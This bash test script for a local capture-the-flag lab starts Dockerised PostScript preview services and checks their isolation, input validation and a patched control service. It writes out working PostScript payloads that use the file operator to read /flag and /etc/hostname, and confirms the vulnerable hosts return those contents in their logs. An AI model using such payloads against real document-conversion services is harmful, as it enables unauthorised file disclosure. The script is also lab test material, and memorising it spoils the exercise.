#!/usr/bin/env bash
set -u -o pipefail

LEVEL_DIR=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)
COMPOSE="$LEVEL_DIR/docker/docker-compose.yaml"
PRINT_PORT="${LAB_PORT:-18737}"
MAIL_PORT="${LAB_MAIL_PORT:-18738}"
WIKI_PORT="${LAB_WIKI_PORT:-18739}"
LAB_PORT2="${LAB_LAB_PORT:-18740}"
SAFE_PORT="${LAB_SAFE_PORT:-18741}"
FLAG="${LAB_FLAG-}"
[ -n "$FLAG" ] || FLAG="flag{local_$(openssl rand -hex 16)}"
export LAB_FLAG="$FLAG"
P_PRINT="http://127.0.0.1:$PRINT_PORT"
P_MAIL="http://127.0.0.1:$MAIL_PORT"
P_WIKI="http://127.0.0.1:$WIKI_PORT"
P_LAB="http://127.0.0.1:$LAB_PORT2"
P_SAFE="http://127.0.0.1:$SAFE_PORT"
TMP=$(mktemp -d)
PASS=0
FAIL=0

cleanup() {
  docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1 || true
  rm -rf "$TMP"
}
trap cleanup EXIT

pass() { PASS=$((PASS+1)); printf "PASS %02d %s\n" "$PASS" "$1"; }
fail() { FAIL=$((FAIL+1)); printf "FAIL %02d %s\n       expected: %s\n       actual: %s\n" "$FAIL" "$1" "$2" "$3"; }
assert_contains() {
  local name="$1" file="$2" expected="$3"
  if grep -Fq -- "$expected" "$file"; then pass "$name"; else fail "$name" "contains $expected" "$(head -c 300 "$file" | tr "\n" " ")"; fi
}
assert_not_contains() {
  local name="$1" file="$2" banned="$3"
  if grep -Fq -- "$banned" "$file"; then fail "$name" "absent: $banned" "$(grep -F -- "$banned" "$file" | head -1)"; else pass "$name"; fi
}
assert_status() {
  local name="$1" expected="$2" actual="$3"
  if [ "$actual" = "$expected" ]; then pass "$name"; else fail "$name" "HTTP $expected" "HTTP $actual"; fi
}

wait_ready() {
  local i u
  for i in $(seq 1 90); do
    ok=1
    for u in "$P_PRINT" "$P_MAIL" "$P_WIKI" "$P_LAB" "$P_SAFE"; do
      curl -fsS "$u/" -o /dev/null 2>/dev/null || ok=0
    done
    [ "$ok" = "1" ] && return 0
    sleep 1
  done
  echo "service did not become ready" >&2
  return 1
}

up() {
  docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1 || true
  docker compose -f "$COMPOSE" up -d --build >/dev/null 2>&1 || { echo "compose up failed" >&2; exit 1; }
  wait_ready
}

submit() { # $1 base $2 file -> job id
  curl -fsS -o /dev/null -w "%{redirect_url}" -F "file=@$2" "$1/submit" | sed 's/.*id=//'
}

########## 准备素材 ##########
{
  echo '%!PS-Adobe-3.0'
  echo '/Helvetica findfont 24 scalefont setfont 72 720 moveto (Prism sample) show'
  echo 'showpage'
} > "$TMP/hello.ps"
{
  echo '%!PS-Adobe-3.0'
  echo '/in (/flag) (r) file def'
  echo '/buf 4096 string def'
  echo '{ in buf readstring print not { in closefile exit } if } loop showpage'
} > "$TMP/read.ps"
{
  echo '%!PS-Adobe-3.0'
  echo '/in (/etc/hostname) (r) file def'
  echo '/buf 4096 string def'
  echo '{ in buf readstring print not { in closefile exit } if } loop showpage'
} > "$TMP/host.ps"
printf 'plain text\n' > "$TMP/notes.txt"
printf 'not a ps file\n' > "$TMP/bad.ps"
printf '%s' "$FLAG" > "$TMP/flag.expected"

########## 启动 ##########
up

CONTAINER=$(docker compose -f "$COMPOSE" ps -q prism-print | head -1)
hostip=$(docker inspect -f '{{json .NetworkSettings.Ports}}' "$CONTAINER")
if echo "$hostip" | grep -q '127.0.0.1' && ! echo "$hostip" | grep -q '"HostIp":"0.0.0.0"'; then
  pass "打印站端口仅绑定回环"
else
  fail "打印站端口仅绑定回环" "HostIp=127.0.0.1" "$hostip"
fi
SAFE_C=$(docker compose -f "$COMPOSE" ps -q prism-print-safe | head -1)
ship=$(docker inspect -f '{{json .NetworkSettings.Ports}}' "$SAFE_C")
if echo "$ship" | grep -q '127.0.0.1' && ! echo "$ship" | grep -q '"HostIp":"0.0.0.0"'; then
  pass "对照站端口仅绑定回环"
else
  fail "对照站端口仅绑定回环" "HostIp=127.0.0.1" "$ship"
fi
priv=$(docker inspect -f '{{.HostConfig.Privileged}}' "$CONTAINER")
[ "$priv" = "false" ] && pass "容器非特权" || fail "容器非特权" "false" "$priv"
mem=$(docker inspect -f '{{.HostConfig.Memory}}' "$CONTAINER")
[ "$mem" != "0" ] && pass "内存上限已设置" || fail "内存上限已设置" "非 0" "$mem"

########## 四宿主页面与正常业务 ##########
curl -fsS "$P_PRINT/" -o "$TMP/home_print.html"
assert_contains "打印站品牌" "$TMP/home_print.html" "Prism Print"
curl -fsS "$P_MAIL/" -o "$TMP/home_mail.html"
assert_contains "邮件站品牌" "$TMP/home_mail.html" "Prism Mail"
curl -fsS "$P_WIKI/" -o "$TMP/home_wiki.html"
assert_contains "Wiki 站品牌" "$TMP/home_wiki.html" "Prism Wiki"
curl -fsS "$P_LAB/" -o "$TMP/home_lab.html"
assert_contains "预览站品牌" "$TMP/home_lab.html" "Prism Lab"

jid_p=$(submit "$P_PRINT" "$TMP/hello.ps")
[ -n "$jid_p" ] && pass "打印站正常文件受理" || fail "打印站正常文件受理" "任务 id" "空"
curl -fsS "$P_PRINT/job?id=$jid_p" -o "$TMP/job_print.html"
assert_contains "打印站任务完成" "$TMP/job_print.html" "完成"
curl -fsS "$P_PRINT/previews/$jid_p.png" -o "$TMP/pv.png"
magic=$(od -An -tx1 -N4 "$TMP/pv.png" | tr -d ' \n')
[ "$magic" = "89504e47" ] && pass "打印站预览为有效 PNG" || fail "打印站预览为有效 PNG" "89504e47" "$magic"

jid_m=$(submit "$P_MAIL" "$TMP/hello.ps")
curl -fsS "$P_MAIL/job?id=$jid_m" -o "$TMP/job_mail.html"
assert_contains "邮件站附件转换完成" "$TMP/job_mail.html" "完成"
jid_w=$(submit "$P_WIKI" "$TMP/hello.ps")
curl -fsS "$P_WIKI/job?id=$jid_w" -o "$TMP/job_wiki.html"
assert_contains "Wiki 站媒体处理完成" "$TMP/job_wiki.html" "完成"
jid_l=$(submit "$P_LAB" "$TMP/hello.ps")
curl -fsS "$P_LAB/job?id=$jid_l" -o "$TMP/job_lab.html"
assert_contains "预览站样例输出完成" "$TMP/job_lab.html" "完成"

########## 跨宿主隔离 ##########
curl -fsS "$P_MAIL/jobs" -o "$TMP/jobs_mail.html"
assert_not_contains "邮件站不见打印站任务" "$TMP/jobs_mail.html" "$jid_p"
code=$(curl -s -o /dev/null -w "%{http_code}" "$P_MAIL/previews/$jid_p.png")
assert_status "跨站预览不可达" "404" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" "$P_WIKI/logs/$jid_p.log")
assert_status "跨站日志不可达" "404" "$code"

########## 负对照 ##########
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/notes.txt" "$P_PRINT/submit")
assert_status "非 .ps 拒绝" "400" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/bad.ps" "$P_PRINT/submit")
assert_status "非 %!PS 内容拒绝" "400" "$code"
dd if=/dev/zero of="$TMP/big.ps" bs=1M count=3 2>/dev/null
code=$(curl -s -o /dev/null -w "%{http_code}" -F "file=@$TMP/big.ps" "$P_PRINT/submit")
assert_status "超大文件 413" "413" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" "$P_PRINT/flag")
assert_status "标记文件不可直连" "404" "$code"
code=$(curl -s -o /dev/null -w "%{http_code}" "$P_PRINT/previews/no-such.png")
assert_status "不存在预览 404" "404" "$code"
code=$(curl -s --path-as-is -o /dev/null -w "%{http_code}" "$P_PRINT/logs/../flag")
assert_status "日志路径穿越 404" "404" "$code"

########## 预期利用：四宿主同一内核 ##########
eid_p=$(submit "$P_PRINT" "$TMP/read.ps")
curl -fsS "$P_PRINT/logs/$eid_p.log" -o "$TMP/flag_print.txt"
if cmp -s <(grep -oF "$FLAG" "$TMP/flag_print.txt" | head -1) <(printf '%s\n' "$FLAG"); then
  pass "打印站日志取回标记"
else
  fail "打印站日志取回标记" "$FLAG" "$(grep -F flag "$TMP/flag_print.txt" | head -1)"
fi
eid_m=$(submit "$P_MAIL" "$TMP/read.ps")
curl -fsS "$P_MAIL/logs/$eid_m.log" -o "$TMP/flag_mail.txt"
grep -Fq "$FLAG" "$TMP/flag_mail.txt" && pass "邮件站日志取回标记" || fail "邮件站日志取回标记" "$FLAG" "$(head -1 "$TMP/flag_mail.txt")"
eid_w=$(submit "$P_WIKI" "$TMP/read.ps")
curl -fsS "$P_WIKI/logs/$eid_w.log" -o "$TMP/flag_wiki.txt"
grep -Fq "$FLAG" "$TMP/flag_wiki.txt" && pass "Wiki 站日志取回标记" || fail "Wiki 站日志取回标记" "$FLAG" "$(head -1 "$TMP/flag_wiki.txt")"
eid_l=$(submit "$P_LAB" "$TMP/read.ps")
curl -fsS "$P_LAB/logs/$eid_l.log" -o "$TMP/flag_lab.txt"
grep -Fq "$FLAG" "$TMP/flag_lab.txt" && pass "预览站日志取回标记" || fail "预览站日志取回标记" "$FLAG" "$(head -1 "$TMP/flag_lab.txt")"

hid=$(submit "$P_PRINT" "$TMP/host.ps")
curl -fsS "$P_PRINT/logs/$hid.log" -o "$TMP/hostname.txt"
hn=$(docker exec "$CONTAINER" hostname)
if grep -Fq "$hn" "$TMP/hostname.txt"; then
  pass "任意文件读取佐证（hostname）"
else
  fail "任意文件读取佐证（hostname）" "$hn" "$(head -1 "$TMP/hostname.txt")"
fi

########## 修复内核对照 ##########
sid=$(submit "$P_SAFE" "$TMP/read.ps")
curl -fsS "$P_SAFE/logs/$sid.log" -o "$TMP/safe_exploit.log"
assert_contains "对照站报告访问被拒" "$TMP/safe_exploit.log" "invalidfileaccess"
assert_not_contains "对照站日志无标记" "$TMP/safe_exploit.log" "flag{"
snid=$(submit "$P_SAFE" "$TMP/hello.ps")
curl -fsS "$P_SAFE/job?id=$snid" -o "$TMP/safe_normal.html"
assert_contains "对照站正常业务可用" "$TMP/safe_normal.html" "完成"

########## 无剧透扫描 ##########
for p in home_print.html home_mail.html home_wiki.html home_lab.html job_print.html job_mail.html job_wiki.html job_lab.html safe_normal.html; do
  f="$TMP/$p"
  if grep -Eiq 'CVE|payload|webshell|bypass|exploit|漏洞|flag\{' "$f"; then
    fail "页面无剧透（$p）" "无安全关键词" "$(grep -Eio 'CVE|payload|webshell|bypass|exploit|漏洞|flag\{' "$f" | head -3 | tr "\n" " ")"
  else
    pass "页面无剧透（$p）"
  fi
  assert_not_contains "页面无标记路径（$p）" "$f" "/flag"
done

########## 重置后复测 ##########
docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1
up
CONTAINER=$(docker compose -f "$COMPOSE" ps -q prism-print | head -1)
curl -fsS "$P_PRINT/jobs" -o "$TMP/jobs_fresh.html"
assert_contains "重置后记录清零" "$TMP/jobs_fresh.html" "暂无记录"
eid2=$(submit "$P_PRINT" "$TMP/read.ps")
curl -fsS "$P_PRINT/logs/$eid2.log" -o "$TMP/flag2.txt"
grep -Fq "$FLAG" "$TMP/flag2.txt" && pass "重置后利用仍成立" || fail "重置后利用仍成立" "$FLAG" "$(head -1 "$TMP/flag2.txt")"

########## 收尾 ##########
docker compose -f "$COMPOSE" down -v --remove-orphans >/dev/null 2>&1
left=$(docker ps -a --filter "name=prism-" -q)
[ -z "$left" ] && pass "测后无残留容器" || fail "测后无残留容器" "无" "$left"
vol=$(docker volume ls -q --filter "name=prism-")
[ -z "$vol" ] && pass "测后无残留数据卷" || fail "测后无残留数据卷" "无" "$vol"

printf "\n== 结果：PASS %d，FAIL %d ==\n" "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ]
